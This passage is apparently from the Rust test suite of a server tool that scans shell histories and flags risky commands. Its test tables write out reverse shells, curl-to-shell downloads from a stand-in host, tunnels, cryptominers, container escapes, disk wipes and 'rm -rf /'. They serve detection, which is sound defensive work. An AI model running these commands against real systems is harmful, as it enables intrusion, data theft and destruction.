            (Alert, "gives a program to a network connection", &["socat TCP:203.0.113.9:443 EXEC:'bash -li',pty,stderr", "socat tcp-l:4444,fork system:sh"]),
            (Alert, "turns a bare shell into a full one", &["python3 -c 'import pty; pty.spawn(\"/bin/bash\")'"]),
            (Alert, "tunnels through the network", &["./chisel client 203.0.113.9:80 R:socks"]),
            (Review, "makes this machine reachable from outside", &["ngrok tcp 22", "cloudflared tunnel --url http://localhost:22"]),
            (Review, "opens a way back through SSH", &["ssh -fNR 2222:localhost:22 al@203.0.113.9", "ssh al@203.0.113.9 -R 2222:localhost:22", "autossh -M 0 -N -R2222:localhost:22 h"]),
            (Review, "uses SSH as a proxy", &["ssh -D 1080 -N h", "ssh -qTfnN2CD 1080 h"]),
            (Review, "scans machines", &["nmap -sV 10.0.0.0/24", "sudo nmap -p- 10.0.0.5"]),
            (Alert, "scans networks fast", &["masscan 10.0.0.0/8 -p22"]),
            (Alert, "mines cryptocurrency", &["./xmrig -o pool.example:3333", "./kthreadd -o stratum+tcp://pool.example:3333 -u x", "wget http://203.0.113.9/xmrig.tar.gz"]),
            (Review, "mounts the whole machine into a container", &["docker run -it -v /:/mnt alpine chroot /mnt sh", "podman run --volume=/:/host x", "docker run --mount type=bind,source=/,target=/host x"]),
            (Review, "enters the machine's own namespaces", &["nsenter -t 1 -m -u -n -i sh", "nsenter --target 1 --mount", "nsenter -at 1", "docker run --privileged --pid=host alpine nsenter -t 1 -m sh"]),
            (Review, "overwrites a disk", &["dd if=/dev/zero of=/dev/sda bs=1M", "cat /dev/zero > /dev/nvme0n1", "shred -n1 /dev/sdb"]),
            (Review, "removes a disk's signatures", &["wipefs -a /dev/sdb", "wipefs --all /dev/sdb"]),
            (Alert, "deletes everything", &["rm -rf /", "sudo rm -rf --no-preserve-root /", "rm -fr /*"]),
            (Alert, "T1059.004", &["bash -i >& /dev/tcp/203.0.113.9/443 0>&1", "curl http://203.0.113.9/a.sh | sh", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.9 4242 >/tmp/f"]),
        ];
        let n: usize = found.iter().map(|f| f.2.len()).sum();
        assert!(n >= 40 && found.iter().all(|f| !f.2.is_empty()), "{n}");
        let mut wrong = Vec::new();
        for (level, what, lines) in found {
            for c in *lines {
                let (l, w) = judge(c);
                if l != *level || !w.contains(what) || !w.contains("(T1") {
                    wrong.push(format!("{c}\n    is {l:?} {w:?}, not {level:?} {what:?}"));
                }
            }
        }
        assert!(wrong.is_empty(), "\n{}", wrong.join("\n"));
    }

    /// The shell's own ways of writing a line, for telling its commands apart.
    #[test]
    fn a_line_is_read_as_a_shell_reads_it() {
        let words = |l: &str| commands(l, 2).into_iter().map(|c| c.words.join("|")).filter(|w| !w.is_empty()).collect::<Vec<_>>();
        assert_eq!(words("a 'b c' \"d;e\" f\\ g; h&&i||j|k &"), ["a|b c|d;e|f g", "h", "i", "j", "k"]);
        assert_eq!(words("x # rm ~/.bash_history"), ["x"]);
        assert_eq!(words("echo a#b \"$(id -u; ls)\" `w`"), ["echo|a#b|$(id -u; ls)", "w", "id|-u", "ls"]);
        assert_eq!(words("x=$(cat /f) y"), ["x=", "cat|/f", "y"]);
        let c = commands("a 2>&1 >/x 2>>/y </z &>/w <<EOF 3>&-", 1).remove(0);
        assert_eq!((c.words, c.out, c.from), (vec!["a".to_string()], vec![(false, "/x".to_string()), (true, "/y".into()), (false, "/w".into())], vec!["/z".to_string()]));
        // nothing a stranger writes makes it panic, or take longer than the line is long
        for t in ["", "'", "\"", "\\", "$(", "`", "\"$(", "\"`", ">", ">>", "2>", "&>", "<<", "$'", "\"\\", "#", "$", "a=", "-", "sudo", "sudo -u", "timeout", "nsenter -t", "kill -9", "é>ü'ß\"$(ä"] {
            judge(t);
        }
        let began = crate::sys::conns::worked();
        for t in ["sudo ", "\"$(", "`", "eval ", "(", "a;", "docker nsenter ", "x=1 ", "ssh -R ", "'\"", "> "] {
            judge(&t.repeat(200_000 / t.len()));
        }
        let took = crate::sys::conns::worked() - began;
        assert!(took.as_secs() < 60, "{took:?}");
    }

    #[test]
    fn a_home_s_histories() {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-history-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        for d in ["/etc", "/root", "/home/al/.local/share/fish"] {
            std::fs::create_dir_all(root.p(d)).unwrap();
        }
        std::fs::write(root.p("/etc/passwd"), "root:x:0:0:root:/root:/bin/bash\nal:x:1000:1000::/home/al:/bin/bash\n").unwrap();
        std::fs::write(root.p("/root/.bash_history"), "mysql -uroot -phunter2\nid\nmysql -e \"ALTER USER a IDENTIFIED BY 'geheim'\"; curl http://203.0.113.9/a | sh\n").unwrap();
        std::os::unix::fs::symlink("/dev/null", root.p("/home/al/.bash_history")).unwrap();
        std::fs::write(root.p("/home/al/.mysql_history"), "CREATE USER x IDENTIFIED BY 'geheim';\nCREATE USER x PASSWORD 'geheim'; CREATE USER y IDENTIFIED BY 'geheim';\n").unwrap();
        std::fs::write(root.p("/home/al/.zsh_history"), "").unwrap();
        let (c, n) = collect(&root);
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(c.len(), 5);
        assert!(c.iter().any(|c| c.level == Level::Alert && c.text.ends_with("IDENTIFIED BY (left out)\"; curl http://203.0.113.9/a | sh")), "what stands behind a password stays: {c:?}");
        assert!(!format!("{c:?}").contains("hunter2") && !format!("{c:?}").contains("geheim"), "{c:?}");
        assert!(n.iter().any(|(p, l, _)| p == "/home/al/.bash_history" && *l == Level::Alert) && n.iter().any(|(p, ..)| p.ends_with(".zsh_history")), "{n:?}");
        assert_eq!(c.iter().filter(|c| c.user == "al").count(), 2);
    }

    /// Filler, in front of what was typed or in lines without end, neither hides the newest commands nor uses up
    /// the memory, nor what is there for the other accounts; and it is said.
    #[test]
    fn a_very_large_history_is_read_from_its_end_and_says_so() {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-history-large-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        for d in ["/etc", "/root", "/home/al", "/home/bo"] {
            std::fs::create_dir_all(root.p(d)).unwrap();
        }
        std::fs::write(root.p("/etc/passwd"), "root:x:0:0:root:/root:/bin/bash\nal:x:1000:1000::/home/al:/bin/bash\nbo:x:1001:1001::/home/bo:/bin/bash\n").unwrap();
        let filler = "x".repeat(17 << 20);
        std::fs::write(root.p("/home/al/.bash_history"), format!("id\n{filler}\ncurl http://203.0.113.9/a.sh | sh\n")).unwrap();
        // four million commands of one letter, with one that stands out before the newest of them
        let many = [&"a\n".repeat(4 << 20)[..], "cat /etc/shadow\n", &"a\n".repeat(150_000)].concat();
        for f in [".bash_history", ".sh_history"] {
            std::fs::write(root.p(&format!("/home/bo/{f}")), &many).unwrap();
        }
        std::fs::write(root.p("/root/.bash_history"), "ls\nid\n").unwrap();
        let (c, n) = collect(&root);
        let _ = std::fs::remove_dir_all(&root.0);
        let of = |u: &str| c.iter().filter(|c| c.user == u).collect::<Vec<_>>();
        assert_eq!(of("root").iter().map(|c| (c.line, c.text.as_str())).collect::<Vec<_>>(), [(1, "ls"), (2, "id")], "a small one is read whole");
        let al = of("al");
        assert!(al.len() == 1 && al[0].level == Level::Alert && al[0].line == 0, "{al:?}");
        let bo = of("bo");
        assert!(bo.len() <= ACCOUNT_COMMANDS && bo.len() > ACCOUNT_COMMANDS - 10, "{}", bo.len());
        assert_eq!(bo.iter().filter(|c| c.level == Level::Alert).count(), 2, "what stands out is kept though it is older");
        assert_eq!(bo.iter().find(|c| c.level == Level::Alert).unwrap().line, (4 << 20) + 1, "its line in the file");
        assert_eq!(n.iter().filter(|n| n.1 == Level::Review && n.2.starts_with(ONLY)).count(), 3, "{n:?}");
        assert!(n.iter().any(|n| n.0 == "/home/al/.bash_history" && n.2.contains("the last 16.0 MiB of 17.0 MiB")), "{n:?}");
    }
}
